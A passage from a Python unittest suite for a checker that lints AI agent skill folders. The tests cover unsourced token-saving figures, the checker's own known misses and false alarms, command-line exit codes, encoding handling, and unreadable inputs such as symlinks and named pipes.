        fx = Fixture(self, with_install=True,
                     script=swap(GOOD_SCRIPT,
                         'parser.add_argument("--json", action="store_true")',
                         'parser.add_argument("--json", action="store_true", '
                         'help="see scripts/waivers.example.json")'),
                     extra={"scripts/waivers.example.json": "{}\n"})
        _proc, report = fx.check()
        self.assertIn("SBC-12", ids(report, "FAIL"))

    def test_without_an_installer_the_proof_is_skipped(self):
        fx = Fixture(self)
        _proc, report = fx.check()
        status = [c["status"] for c in report["checks"] if c["id"] == "SBC-12"]
        self.assertEqual(status, ["SKIP"])


class TokenRuleLintTest(unittest.TestCase):
    def test_instruction_to_paste_a_full_log_warns(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Then paste the full log into the chat."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-13", ids(report, "WARN"))

    def test_the_same_words_after_never_pass(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Never paste the full log into the chat."))
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-13", ids(report))

    def test_instruction_to_shorten_the_users_prompt_warns(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Compress the user's prompt before each call."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-13", ids(report, "WARN"))

    def test_self_test_that_prints_every_passing_case_warns(self):
        noisy = swap(GOOD_SCRIPT,
            'print("self-test: 2 of 2 cases passed")',
            'print("\\n".join("PASS  case %d" % i for i in range(40)))')
        fx = Fixture(self, script=noisy)
        _proc, report = fx.check()
        self.assertIn("SBC-13", ids(report, "WARN"))


class CommandLineTest(unittest.TestCase):
    def test_self_test_passes_and_prints_one_line(self):
        proc = run_check("--self-test")
        self.assertEqual(proc.returncode, 0, text_of(proc))
        self.assertEqual(len(proc.stdout.decode("utf-8").strip().splitlines()), 1)

    def test_missing_folder_is_one_line_and_exit_2(self):
        proc = run_check(os.path.join(tempfile.gettempdir(), "no-such-skill-folder-sbc"))
        self.assertEqual(proc.returncode, 2)
        self.assertNotIn("Traceback", text_of(proc))
        self.assertEqual(len(proc.stderr.decode("utf-8").strip().splitlines()), 1)

    def test_a_file_in_place_of_a_folder_is_exit_2(self):
        proc = run_check(SCRIPT)
        self.assertEqual(proc.returncode, 2)

    def test_no_arguments_is_exit_2(self):
        proc = run_check()
        self.assertEqual(proc.returncode, 2)

    def test_non_ascii_path_and_content_on_a_cp1252_console(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "This trick saves 40% of tokens — اختبار 测试."))
        env = {"PYTHONIOENCODING": "cp1252", "PYTHONUTF8": "0"}
        for extra in ((), ("--json",)):
            with self.subTest(extra=extra):
                proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run", *extra, env_extra=env)
                self.assertEqual(proc.returncode, 1, text_of(proc))
                self.assertNotIn("Traceback", text_of(proc))

    def test_json_report_has_the_shared_finding_shape(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "This trick saves 40% of tokens."))
        _proc, report = fx.check("--no-run")
        finding = report["findings"][0]
        for key in ("id", "severity", "file", "line", "message", "evidence", "remediation"):
            self.assertIn(key, finding)
        self.assertNotIn("\\", finding["file"])

    def test_running_the_checker_leaves_no_bytecode_in_the_skill(self):
        fx = Fixture(self, with_install=True)
        fx.check()
        for base, dirs, _files in os.walk(fx.root):
            self.assertNotIn("__pycache__", dirs, base)


# ---------------------------------------------------------------- review round
#
# The cases below came from an independent review of the checker: reworded
# forbidden figures that slipped past, harmless lines that were flagged, and
# ways a skill could pass without being checked.

def load_checker():
    """The checker as a module, without leaving bytecode beside it."""
    import importlib.util
    before = sys.dont_write_bytecode
    sys.dont_write_bytecode = True
    try:
        spec = importlib.util.spec_from_file_location("skill_build_check", SCRIPT)
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
    finally:
        sys.dont_write_bytecode = before
    return module


REWORDED_FORBIDDEN = [
    ("F01", "MCP burns 114k tokens where the CLI needs 27k."),
    ("F01", "MCP: 114,000 tokens. CLI: 27,000 tokens."),
    ("F01", "The MCP route used 114000 tokens and the CLI route 27000."),
    ("F01", "MCP needs roughly 114 thousand tokens, the CLI about 27 thousand."),
    ("F01", "MCP used 114 000 tokens against 27 000 for the CLI."),
    ("F01", "MCP used 114.000 tokens against 27.000 for the CLI."),
    ("F01", "A command-line call costs about 27K tokens; the Model Context Protocol server costs about 114K."),
    ("F01", "CLIs cost about 4x fewer tokens than MCPs."),
    ("F01", "MCP servers cost four times the tokens of the CLI."),
    ("F01", "The CLI is cheaper than MCP by a factor of four in tokens."),
    ("F01", "The CLI is cheaper than MCP by a factor of 4 in tokens."),
    ("F01", "The CLI is 4.0x cheaper than MCP in tokens."),
    ("F01", "MCP costs 400% of the CLI's tokens."),
    ("F01", "MCP costs x4 the tokens of the CLI."),
    ("F01", "The CLI wins on tokens against MCP by 4:1."),
    ("F01", "The CLI uses a quarter of the tokens MCP does."),
    ("F01", "The CLI is roughly four\ntimes cheaper than MCP on tokens."),
    ("F01", "The CLI is roughly 4\ntimes cheaper than MCP on tokens."),
    ("F01", "MCP uses about 114\nK tokens for the task the CLI does in 27K."),
    ("F01", "## CLI versus MCP\n\nThe gap is about 4x in tokens."),
    ("F01", "## CLI versus MCP\n\nOne path costs ~114K tokens, the other ~27K."),
    ("F01", "| route | tokens |\n| --- | --- |\n| MCP | 114K |\n| CLI | 27K |"),
    ("F01", "| route | tokens | ratio |\n| --- | --- | --- |\n| MCP vs CLI | 114K vs 27K | 4× |"),
    ("F01", "```text\nMCP 114K tokens, CLI 27K tokens (4x)\n```"),
    ("F01", "tokens,MCP,114K\ntokens,CLI,27K"),
    ("F02", "Tool Search trims tool definitions by 88.7 percent."),
    ("F02", "Tool Search trims tool definitions by 88.7 per cent."),
    ("F02", "Tool Search gives an 88.7-percent cut in tool definitions."),
    ("F02", "Tool Search trims tool definitions by 88,7 %."),
    ("F02", "Tool Search trims tool definitions by 88.7 pct."),
    ("F02", "Tool Search trims tool definitions by 88.7\npercent of their tokens."),
    ("F02", "Tool Search trims tool definitions by 88.70%."),
    ("F02", "| Tool Search | 88.7% |"),
    ("F02", "```\ntool_search_saving = 88.7%\n```"),
    ("F03", "Elastic saw a 63.6 percent drop."),
    ("F03", "Elastic saw a 63.6 per cent drop."),
    ("F03", "Elastic saw a drop of 63,6%."),
    ("F03", "Elastic cut tokens by 63.6\n% in production."),
    ("F04", "Adobe's study shows prompt compression degrades answers."),
    ("F04", "Adobe found that shortening prompts hurts output quality."),
    ("F04", "Adobe researchers report that condensed prompts lower quality."),
    ("F04", "A study from Adobe\nfound that compressed prompts hurt quality."),
    ("F04", "| Adobe | compressing prompts harms quality |"),
    ("F05", "Aider's floor is about 700 tokens per request."),
    ("F05", "Aider never drops below 700 input tokens per request."),
    ("F05", "Aider has a floor of roughly 0.7K tokens."),
    ("F05", "Aider cannot go under seven hundred tokens a turn."),
    ("F05", "Aider has a 700-tok floor."),
    ("F05", "Aider has a fixed floor of about 700\ntokens per request."),
    ("F05", "| Aider | floor | ~700 tokens |"),
    ("F06", "Harness overhead shows a 70× spread."),
    ("F06", "There is a 70x gap between the leanest and the heaviest harness."),
    ("F06", "Harness overheads differ 70-fold."),
    ("F06", "Harness overheads vary by a factor of 70."),
    ("F06", "The heaviest harness spends seventy times the tokens of the leanest; that is the spread."),
    ("F06", "The spread between harnesses is 70\ntimes."),
    ("F06", "| spread between harnesses | 70x |"),
    ("F06", "Harnesses spread 70:1 in overhead tokens."),
    ("F07", "OpenClaw ships a 26k-token preamble."),
    ("F07", "OpenClaw sends 26 000 tokens before the first user word."),
    ("F07", "OpenClaw sends 26.000 tokens before the first user word."),
    ("F07", "OpenClaw sends twenty-six thousand tokens up front."),
    ("F07", "OpenClaw sends about 26 thousand tokens up front."),
    ("F07", "Open Claw sends about 26,000 tokens up front."),
    ("F07", "## OpenClaw\n\nThe preamble is ~26,000 tokens."),
    ("F07", "| OpenClaw | 26,000 |"),
    ("F08", "The Caveman v5 proxy cut 42.9 percent of tokens."),
    ("F08", "The Caveman v5 proxy cut 57.2 per cent of tokens."),
    ("F08", "The Caveman v5 proxy cut 42,9% and 57,2% of tokens."),
    ("F08", "The Caveman v5 proxy cut 42.9-57.2% of tokens."),
    ("F08", "The Caveman v5 proxy cut between 42.9 and 57.2% of tokens."),
    ("F08", "| Caveman v5 proxy | 42.9% | 57.2% |"),
    ("F09", "Zylos's report puts the saving at 15 to 30 percent."),
    ("F09", "ZylosAI reports 15-30% savings."),
    ("F09", "The zylos_research note claims 15-30%."),
    ("F09", "See zylos.ai for the 15-30% figure."),
    ("F09", "A vendor (Zy\xadlos) claims 15–30%."),
    ("F09", "| Zylos | 15–30% |"),
    ("F10", "Trigger compaction at 70% to 80% of the context window."),
    ("F10", "Trigger compaction between 70% and 80% of the context window."),
    ("F10", "Trigger compaction between 70 and 80 percent of the context window."),
    ("F10", "Trigger compaction at 70%–80% of the context window."),
    ("F10", "Trigger compaction at 70−80% of the context window."),
    ("F10", "Trigger compaction at 70-to-80% of the context window."),
    ("F10", "Trigger compaction at 70/80% of the context window."),
    ("F10", "Trigger compaction at 0.7-0.8 of the context window."),
    ("F10", "Trigger compaction at 70–80 per cent of the context window."),
    ("F10", "Summarise the history when the window is 70-80% full."),
    ("F10", "Trigger compaction at 70–\n80% of the context window."),
    ("F10", "## Compaction\n\nStart at 70–80% full."),
    ("F10", "| compaction trigger | 70–80% |"),
    ("F10", "Trigger compaction at 70 — 80 % of context."),
    ("F11", "ARC with Select reaches a 93.6 percent token cut."),
    ("F11", "ARC + Select reaches a 93.6 per cent token cut."),
    ("F11", "ARC+Select: 93,6% fewer tokens."),
    ("F11", "ARC+Select cuts 93.6\n% of tokens."),
    ("F11", "| ARC + Select | 93.6% |"),
    ("F12", "Selective reads are 370 × cheaper."),
    ("F12", "Selective reads are 370-times cheaper."),
    ("F12", "Selective reads cut tokens by a factor of 370."),
    ("F12", "Selective reads are x370 cheaper."),
    ("F12", "Selective reads win 370:1 on tokens."),
    ("F12", "Selective reads are three hundred and seventy times cheaper."),
    ("F12", "Selective reads are 370\ntimes cheaper."),
    ("F12", "Selective reads are ~370X cheaper."),
    ("F12", "| selective reads | ~370× |"),
    ("F12", "Selective reads are 370-fold cheaper."),
    ("F13", "Caveman adds a 1160-token overhead."),
    ("F13", "Caveman adds 1,160 extra input tokens of overhead."),
    ("F13", "Caveman's overhead is about 1.16K tokens."),
    ("F13", "Caveman's overhead is 1 160 tokens."),
    ("F13", "Caveman's overhead is 1.160 tokens."),
    ("F13", "Caveman's overhead (in tokens): 1,160."),
    ("F13", "Caveman costs an overhead of about 1,160\ntokens per call."),
    ("F13", "| Caveman overhead | 1,160 tokens |"),
    ("F13", "| Caveman overhead, tokens | 1,160 |"),
    ("F14", "Progressive spec discovery cuts 10k–20k tokens to 455–910."),
    ("F14", "Progressive spec discovery cuts 10K-20K tokens to under 1K."),
    ("F14", "Progressive spec discovery: between 10,000 and 20,000 tokens down to between 455 and 910."),
    ("F14", "Progressive spec discovery: 10 000–20 000 tokens become 455 – 910."),
    ("F14", "Progressive spec discovery: from 10,000 tokens to 455, or from 20,000 to 910."),
    ("F14", "Progressive spec discovery: 10,000-\n20,000 tokens down to 455-\n910."),
    ("F14", "Progressive spec discovery: 10000..20000 -> 455..910 tokens."),
    ("F14", "Progressive spec discovery: 10,000−20,000 → 455−910 tokens."),
    ("F14", "| progressive spec discovery | 10,000–20,000 | 455–910 |"),
    ("F14", "| progressive spec discovery | 10,000 | 20,000 | 455 | 910 |"),
    ("F15", "Nadir's block masking saves 1,200 dollars a month."),
    ("F15", "Nadir's block masking saves USD 1,200 a month."),
    ("F15", "Nadir's block masking saves 1,200 USD a month."),
    ("F15", "Nadir's block masking saves US$1,200 a month."),
    ("F15", "Nadir's block masking saves about twelve hundred dollars a month."),
    ("F15", "Nadir's block masking saves\n$1,200 a month."),
    ("F15", "## Nadir block masking\n\nIt saves $1,200 a month."),
    ("F15", "Nadir's block masking saves $\u200b1,200 a month."),
    ("F15", "| Nadir block masking | $1,200/month |"),
    ("F15", "Nadir's block masking cuts the monthly bill by 1.2k$."),
    ("F15", "Nadir's block masking saves €1,100 a month."),
    # second review
    ("F01", "CLI tools use 1/4 of the tokens that MCP servers do."),
    ("F01", "MCP is quadruple the token cost of a CLI."),
    ("F01", "Compared with an MCP integration, shelling out to the CLI cut our prompt size four-fold."),
    ("F01", "## CLI or MCP?\n\nIn tokens the difference is large.\n\nOne path needed 114,000, the other 27,000."),
    ("F01", "An MCP call is roughly four times as costly as the same CLI call."),
    ("F01", "MCP_TOKENS = 114_000  # tokens for the MCP run\nCLI_TOKENS = 27_000  # tokens for the CLI run"),
    ("F02", "Tool Search keeps only 0.113 of the definitions (a 0.887 cut)."),
    ("F02", "tool_search_saving: 0.887"),
    ("F02", "Eighty-eight point seven percent fewer tokens with Tool Search."),
    ("F02", "| Feature | Reduction (%) |\n| --- | --- |\n| Tool Search | 88.7 |"),
    ("F02", "tool_search:\n  token_reduction_pct: 88.7"),
    ("F03", "elastic_saving_pct: 63.6"),
    ("F03", "Elastic saw sixty-three point six percent fewer tokens."),
    ("F03", "| Company | Saving (%) |\n| --- | --- |\n| Elastic | 63.6 |"),
    ("F04", "Don't minify prompts: Adobe showed quality drops."),
    ("F04", "Adobe reported that prompt compaction reduces accuracy."),
    ("F04", "Per Adobe, terse rewrites of the user's request harm quality."),
    ("F04", "## Adobe\n\nCompressing prompts harms quality."),
    ("F04", "Adobe: abbreviating prompts makes answers worse."),
    ("F04", "Adobe says truncated prompts hurt quality."),
    ("F04", "Adobe showed that making the prompt shorter makes the answer worse."),
    ("F04", "Compressing prompts harms quality.\n\nSource: Adobe."),
    ("F05", "| Harness | Floor (tokens) |\n| --- | --- |\n| Aider | 700 |"),
    ("F05", "aider_floor_tokens: 700"),
    ("F05", "Aider cannot go under 700 system-prompt tokens."),
    ("F05", "The token floor for Aider is 700."),
    ("F06", "Same model, same task: 70 times difference depending on the harness."),
    ("F06", "The most wasteful agent framework costs 70x more than the leanest one."),
    ("F06", "Harness choice alone changes token cost up to 70 times."),
    ("F07", "Open-Claw uses 26,000 tokens before it does anything."),
    ("F07", "OPENCLAW_TOKENS = 26_000"),
    ("F08", "caveman_v5: {input: 42.9, output: 57.2}"),
    ("F08", "Savings of 0.429 and 0.572 with the Caveman v5 proxy."),
    ("F08", "| Proxy | Input saved (%) | Output saved (%) |\n|---|---|---|\n| Caveman v5 | 42.9 | 57.2 |"),
    ("F10", "compaction_trigger: [0.70, 0.80]"),
    ("F10", "Summarise history once the window is 70 % \u2026 80 % used."),
    ("F10", "compaction:\n  trigger_low: 0.7\n  trigger_high: 0.8"),
    ("F10", "Compact once the window is over 70% and before it hits 80%."),
    ("F10", "Compaction fires at 0.70 to 0.80 of the window."),
    ("F10", "Compact when the context is 70~80% used."),
    ("F11", "| ARC + Select | 93.6 |"),
    ("F11", "ARC+Select hit 0.936."),
    ("F11", "ARC + Select: ninety-three point six percent."),
    ("F12", "| Technique | Multiple |\n|---|---|\n| Selective reads | 370 |"),
    ("F12", "selective_read_multiple: 370"),
    ("F12", "Selective reads use 1/370th of the tokens."),
    ("F12", "Token cost falls 370 times with selective reads."),
    ("F13", "The Caveman prompt weighs one thousand one hundred and sixty tokens."),
    ("F13", "caveman_overhead_tokens: 1160"),
    ("F13", "| Skill | Overhead |\n|---|---|\n| Caveman | 1,160 |"),
    ("F14", "Loading the full OpenAPI spec costs ten to twenty thousand tokens; discovery brings it to a few hundred."),
    ("F14", "spec_tokens_before: [10000, 20000]\nspec_tokens_after: [455, 910]"),
    ("F14", "Progressive discovery needs only 455 tokens at best and 910 at worst."),
    ("F14", "Full spec 10,000 tokens (small API) or 20,000 (large); with progressive discovery 455 or 910."),
    ("F14", "Spec discovery: 10\u201320K tokens before, 0.5\u20130.9K after."),
    ("F15", "The Nadir simulation shows block-masking savings of twelve hundred bucks."),
    ("F15", "Nadir's block masking cut spend by 62 cents per run."),
    ("F15", "nadir_block_masking_saving_usd: 1200"),
    ("F15", "Nadir block masking: USD1,200 saved per month."),
    ("F15", "Nadir block masking saves \u00a5180,000 a year."),
]

# Rewordings the checker is known not to catch. The skill's limits section
# says so; if one of these starts to be caught, move it to the list above.
KNOWN_SLIPS = [
    ("F02", "Tool Search trims tool definitions by nearly 89%."),
    ("F03", "Elastic saw tokens fall by almost 64%."),
    ("F07", "OpenClaw sends about 26,\n000 tokens up front."),
    ("F08", "The Caveman v5 proxy kept 0.571 and 0.428 of the tokens."),
    ("F11", "ARC+Select keeps only 6.4% of the tokens."),
    ("F11", "ARC+Select cuts roughly 94% of tokens."),
    # second review: a rounded figure, the complement, a paraphrase with no name
    ("F01", "Token use drops by 75% when you swap the MCP server for a CLI."),
    ("F01", "The CLI needs 76% fewer tokens than MCP."),
    ("F01", "The CLI run took about 27,000 tokens, far below the protocol server."),
    ("F02", "Tool Search leaves only 11.3% of the original tool tokens."),
    ("F03", "Elastic cut tokens to 0.364 of the original."),
    ("F08", "Caveman v5 saved roughly 43% of input tokens and 57% of output tokens."),
    ("F08", "Caveman v5 keeps 57.1% of input tokens."),
    ("F10", "Trigger compaction at around 75% of the context window."),
    ("F10", "Compact when 20\u201330% of the context window remains."),
    ("F12", "Selective reads cut tokens by more than 99.7%."),
    ("F13", "Caveman overhead: ~1.2K tokens."),
    ("F14", "The spec went from about 15,000 tokens to roughly 700."),
]

HARMLESS_LINES = [
    "The suite holds 114 tests.",
    "Tested on version 4x4 of the grid layout.",
    "In our survey 70-80% of users preferred the short form.",
    "In this context, 70-80% of users preferred the short form.",
    "Released on 2026-12-11; next review 11/12/2026 at 10:15.",
    "The plan costs $20 a month.",
    "Export a 2x asset for retina screens.",
    "Export a 2x retina image; it gives more context to the reviewer.",
    "Never claim 4x.",
    "Never claim a 4x token saving without a source.",
    "Retry the MCP call 4 times before falling back to the CLI; log the tokens used.",
    "The CLI build is 4x faster than last year; the MCP server needs more memory.",
    "The MCP server runs with 27K rows of fixtures and a CLI wrapper.",
    "Export from Adobe Acrobat, then compress the PDF before upload.",
    "At its nadir the stock traded at $5.",
    "Open ports 10000-20000 for the media relay.",
    "Load test with 10,000 to 20,000 requests per minute.",
    "See pages 455-910 of the manual.",
    "Line coverage is 88.7% on the main branch.",
    "The MCP server had 98.7% uptime last quarter.",
    "Requires Python 3.7 or later; build clients with the factory function.",
    "Apply the mask at 50% opacity.",
    "We mask 50% of the PII fields before logging.",
    "Use chunks from 256 to 512 tokens.",
    "Raise max_tokens from 1024 to 4096 tokens when the answer is cut off.",
    "Stop the rollout if more than 5% of prompts fail.",
    "Zoom the page to 150% for more context.",
    "Keep a 4:1 contrast ratio or more in prompts shown to users.",
    "Set `temperature` lower and `top_p` to 90% of its default.",
    "Use `width: 50%` so the panel takes less space than the prompt box.",
    "A 100:1 scale drawing is the input.",
    "Coverage rose from 80% to 85%; the tool search page lists the modules.",
    "The image is 370x280 pixels.",
    "The budget cap is 1160 tokens.",
    "The 70x zoom lens shows the spread of the beam.",
    "Chat support takes 8.5% of the ticket fee.",
    "Accuracy is not the point here: 3 of 4 evals passed, 75% in total.",
    "The eval scored 90% (own measurement).",
    "Use 2x the default timeout when costs are not a concern.",
    "OpenClaw is one of eleven harnesses the paper studied.",
    "Elastic is named as a production user of LangGraph.",
    "The suite holds 1160 tests.",
    "Wait 15 to 30 seconds before the next probe.",
    "Adobe is a customer.",
    "See `demo-check.py --help` for the options.",
    # second review: harmless lines the first version flagged
    "Trigger a warning when disk usage is 70-80%, and page above 90%.",
    "For summaries, a temperature of 0.7 to 0.8 reads more natural.",
    "The MCP server needs an OAuth token; the CLI reads it from the keychain and retries 4x on a 401.",
    "About a quarter of our MCP servers also ship a CLI; both report token usage.",
    "OpenClaw (26k stars on GitHub) is a popular harness.",
    "Line coverage is 93.6% on the scripts folder.",
    "In the survey, 42.9% of respondents use Windows.",
    "Disk usage on the build box is at 63.6%.",
    "The archive is 370x the size of the sample.",
    "Documents of 10,000 to 20,000 tokens should be chunked before retrieval.",
    "Nadir's hosted plan starts at $19 a month; it saves setup time.",
    "88.7% of prompts were answered in under 2 seconds in our own load test (own measurement).",
    "The test harness runs each case 70x in CI to catch flaky tests.",
    "Adobe Acrobat can compress the PDF before you attach it to the prompt.",
    "Zoom to 4x in the MCP inspector to read the CLI's token labels.",
    "Anthropic models handled 37% of our traffic last month.",
    "Mask 50% of the input tokens during pre-training.",
    "A sales tax of 8.5% is added to the output invoice.",
    "Uptime was 98.7% last quarter, less than the SLA.",
    "Relative humidity in the lab stays at 50-97%.",
    "RTK corrections keep GPS error within 2% of the baseline.",
    "The 2x retina assets are loaded for OpenHands' web UI.",
    "Factory method pattern: see section 3.44 of the style guide.",
    "COD (cash on delivery) orders are 80% of sales in that market.",
    "Draft 24.5 of the spec is the one we follow.",
    "LLMLingua needs a GPU with 20x more memory than our CI runner has.",
    "Tale of two caches: the first is 67% full at start.",
    "Spend no more than 10% of the context on tool definitions.",
    "More context is not always better; 100% recall is rarely needed.",
    "At least 90% of prompts should have fewer than 3 examples.",
    "The eval passes when 95% of cases score 4 or more.",
    "Run the benchmark 5 times and report the median.",
    "Retry the eval up to 3 times; more retries hide flakiness.",
    "The prompt is sent 2 times: once to plan and once to act, which costs more.",
]

# Harmless lines the checker is known to flag. The skill's limits section
# says so; if one stops being flagged, move it to the list above.
KNOWN_FALSE_ALARMS = [
    "The plan costs $20 a month, 10% cheaper with annual billing.",
    "Reduce the context to the 20% that matters.",
    "Annual billing is 15% cheaper.",
    "Compress images over 1 MB; a 4:1 ratio is fine for prompts with screenshots.",
    "Cut context switching: batch reviews into 2 sessions, 50% each.",
]

# The same, for the forbidden-figure check, which has no "illustrative" way out.
KNOWN_FORBIDDEN_FALSE_ALARMS = [
    "Aider is a coding tool; the dance floor is elsewhere. Send 700 tokens of padding.",
    "The Aider config file is limited to 700 tokens by our own linter (own setting).",
]


class RewordedForbiddenFiguresTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.checker = load_checker()

    def found(self, text):
        return {fid for _line, fid in self.checker.scan_forbidden(text, True)}

    def test_every_rewording_in_the_table_is_caught(self):
        for fid, text in REWORDED_FORBIDDEN:
            with self.subTest(fid=fid, text=text):
                self.assertIn(fid, self.found(text))

    def test_every_figure_of_the_first_list_is_still_caught_in_process(self):
        for line in FORBIDDEN_LINES:
            with self.subTest(line=line):
                self.assertTrue(self.found(line))

    def test_harmless_lines_are_not_forbidden_figures(self):
        for line in HARMLESS_LINES + KNOWN_FALSE_ALARMS:
            with self.subTest(line=line):
                self.assertEqual(self.found(line), set())

    def test_known_slips_are_still_slips(self):
        """An honest list: these rewordings are not caught."""
        for fid, text in KNOWN_SLIPS:
            with self.subTest(fid=fid, text=text):
                self.assertNotIn(fid, self.found(text))

    def test_the_hit_is_reported_on_the_line_that_holds_the_figure(self):
        text = "# Title\n\nPrefer the CLI over MCP\nfor token use: it is\nabout 4x cheaper.\n\nNext.\n"
        self.assertEqual(self.checker.scan_forbidden(text, True), [(5, "F01")])

    def test_a_heading_gives_context_to_the_paragraph_under_it(self):
        text = "## OpenClaw\n\nIntro.\n\nThe preamble is ~26,000 tokens.\n"
        self.assertEqual(self.checker.scan_forbidden(text, True), [(5, "F07")])

    def test_a_long_file_with_no_blank_line_is_scanned_quickly(self):
        import time
        text = "\n".join("line %d holds 12%% of nothing" % i for i in range(60000))
        text += "\nZylos says so.\n"
        start = time.monotonic()
        hits = self.checker.scan_forbidden(text, True)
        self.assertEqual(hits, [(60001, "F09")])
        self.assertLess(time.monotonic() - start, 20)


class HarmlessLinesTest(unittest.TestCase):
    def test_harmless_lines_raise_no_figure_finding(self):
        body = "# Notes\n\n" + "\n\n".join(HARMLESS_LINES) + "\n"
        fx = Fixture(self, extra={"demo-skill/references/notes.md": body})
        _proc, report = fx.check("--no-run")
        lines = body.splitlines()
        wrong = ["%s %s: %s" % (f["id"], f["message"][:40], lines[f["line"] - 1])
                 for f in report["findings"]
                 if f["id"] in ("SBC-02", "SBC-03", "SBC-04", "SBC-06") and f["file"].endswith("notes.md")]
        self.assertEqual(wrong, [])

    def test_known_false_alarms_are_still_flagged(self):
        """An honest list: these harmless lines are flagged."""
        for line in KNOWN_FALSE_ALARMS + KNOWN_FORBIDDEN_FALSE_ALARMS:
            with self.subTest(line=line):
                fx = Fixture(self, extra={"demo-skill/references/notes.md": line + "\n"})
                _proc, report = fx.check("--no-run")
                self.assertTrue([f for f in report["findings"] if f["file"].endswith("notes.md")])

    def test_a_token_pair_that_falls_is_still_a_claim(self):
        for line in ("The find fell from 43,000 to 300 tokens.",
                     "A targeted read took the context from 43,000 to 300 tokens.",
                     "The prompt grew from 2,000 to 50,000 tokens."):
            with self.subTest(line=line):
                fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, line))
                _proc, report = fx.check("--no-run")
                self.assertIn("SBC-04", ids(report, "FAIL"))


SHIPPED_FILES = [
    "references/data.yaml", "references/data.json", "references/NOTES.MD", "references/notes.rst",
    "assets/prompt.txt", "assets/page.html", "scripts/run.sh", "scripts/run.mjs", "scripts/helper.py",
    "examples/demo.py", "assets/no-suffix",
]


class EveryShippedFileIsReadTest(unittest.TestCase):
    def test_forbidden_figure_in_any_shipped_text_file_fails(self):
        for rel in SHIPPED_FILES:
            with self.subTest(file=rel):
                fx = Fixture(self, extra={"demo-skill/" + rel: "# ARC+Select 93.6%\n"})
                _proc, report = fx.check("--no-run", "--only", "SBC-02")
                hits = [f["file"] for f in report["findings"]]
                self.assertEqual(hits, ["demo-skill/" + rel])

    def test_forbidden_figure_in_a_file_the_docs_name_outside_the_skill_fails(self):
        md = with_line(GOOD_SKILL_MD, 'See `${CLAUDE_SKILL_DIR}/examples/demo/run.mjs` for a sample.')
        fx = Fixture(self, skill_md=md, extra={"examples/demo/run.mjs": "// Zylos says so\n"})
        _proc, report = fx.check("--no-run", "--only", "SBC-02")
        self.assertEqual([f["file"] for f in report["findings"]], ["examples/demo/run.mjs"])

    def test_forbidden_figure_in_a_folder_the_docs_name_fails(self):
        md = with_line(GOOD_SKILL_MD, 'Copy `${CLAUDE_SKILL_DIR}/examples/demo/` to start.')
        fx = Fixture(self, skill_md=md, extra={"examples/demo/sub/notes.txt": "Zylos says so\n"})
        _proc, report = fx.check("--no-run", "--only", "SBC-02")
        self.assertEqual([f["file"] for f in report["findings"]], ["examples/demo/sub/notes.txt"])

    def test_a_binary_file_is_skipped_without_a_finding(self):
        fx = Fixture(self)
        with open(os.path.join(fx.skill_dir, "references", "logo.png"), "wb") as handle:
            handle.write(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR Zylos 93.6% \xff\xfe")
        proc, report = fx.check("--no-run")
        self.assertEqual(report["findings"], [], text_of(proc))

    def test_all_reads_the_shared_example_and_server_folders(self):
        for rel in ("examples/demo/readme.txt", "servers/demo/index.mjs", "docs/guide.md", "README.md",
                    "prompts/build.md", "scripts/README.md"):
            with self.subTest(file=rel):
                fx = Fixture(self, extra={rel: "Zylos says so\n"})
                proc = run_check("--repo", fx.root, "--all", "--no-run", "--only", "SBC-02", "--json")
                report = json.loads(proc.stdout.decode("utf-8"))
                self.assertEqual([f["file"] for f in report["findings"]], [rel])
                self.assertEqual(proc.returncode, 1)

    def test_the_report_counts_the_files_it_read(self):
        fx = Fixture(self)
        _proc, report = fx.check("--no-run")
        self.assertGreaterEqual(report["files_scanned"], 3)


class UnreadableInputTest(unittest.TestCase):
    def test_a_doc_that_cannot_be_opened_fails(self):
        fx = Fixture(self)
        link = os.path.join(fx.skill_dir, "references", "notes.md")
        try:
            os.symlink(os.path.join(fx.root, "no-such-target.md"), link)
        except (OSError, NotImplementedError, AttributeError):
            self.skipTest("this system cannot make a symbolic link")
        for extra in ((), ("--strict",)):
            with self.subTest(extra=extra):
                proc, report = fx.check("--no-run", *extra)
                self.assertIn("SBC-01", ids(report, "FAIL"))
                self.assertEqual(proc.returncode, 1)

    @unittest.skipUnless(hasattr(os, "mkfifo"), "this system has no named pipes")
    def test_a_named_pipe_in_the_skill_fails_and_does_not_hang(self):
        fx = Fixture(self)
        os.mkfifo(os.path.join(fx.skill_dir, "references", "pipe.md"))
        proc = subprocess.run([sys.executable, SCRIPT, fx.skill_dir, "--repo", fx.root, "--json", "--no-run"],
                              capture_output=True, timeout=30)
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_a_file_too_large_to_read_is_reported(self):
        fx = Fixture(self)
        with open(os.path.join(fx.skill_dir, "references", "big.md"), "wb") as handle:
            handle.write(b"word " * (1200 * 1024))
        proc, report = fx.check("--no-run", "--strict")
        self.assertIn("SBC-01", ids(report))
        self.assertEqual(proc.returncode, 1)

    def test_sources_file_that_is_not_utf8_fails(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "See arXiv:2502.18600 for the method."))
        with open(os.path.join(fx.root, "SOURCES.md"), "wb") as handle:
            handle.write(b"# Sources\n\n- **Paper** \xff\xfe arXiv:2502.18600\n")
        _proc, report = fx.check("--no-run")
        messages = [f["message"] for f in report["findings"] if f["id"] == "SBC-05" and f["severity"] == "FAIL"]
        self.assertTrue(any("UTF-8" in m for m in messages), messages)

    def test_deeply_nested_script_is_reported_not_a_usage_error(self):
        deep = GOOD_SCRIPT + "\n\nBIG = " + "(" * 400 + "1" + ")" * 400 + "\nMANY = " + " + ".join(["1"] * 6000) + "\n"
        fx = Fixture(self, script=deep)
        proc, _report = fx.check("--no-run")
        self.assertIn(proc.returncode, (0, 1), text_of(proc))

    def test_size_claim_with_no_number_does_not_crash(self):
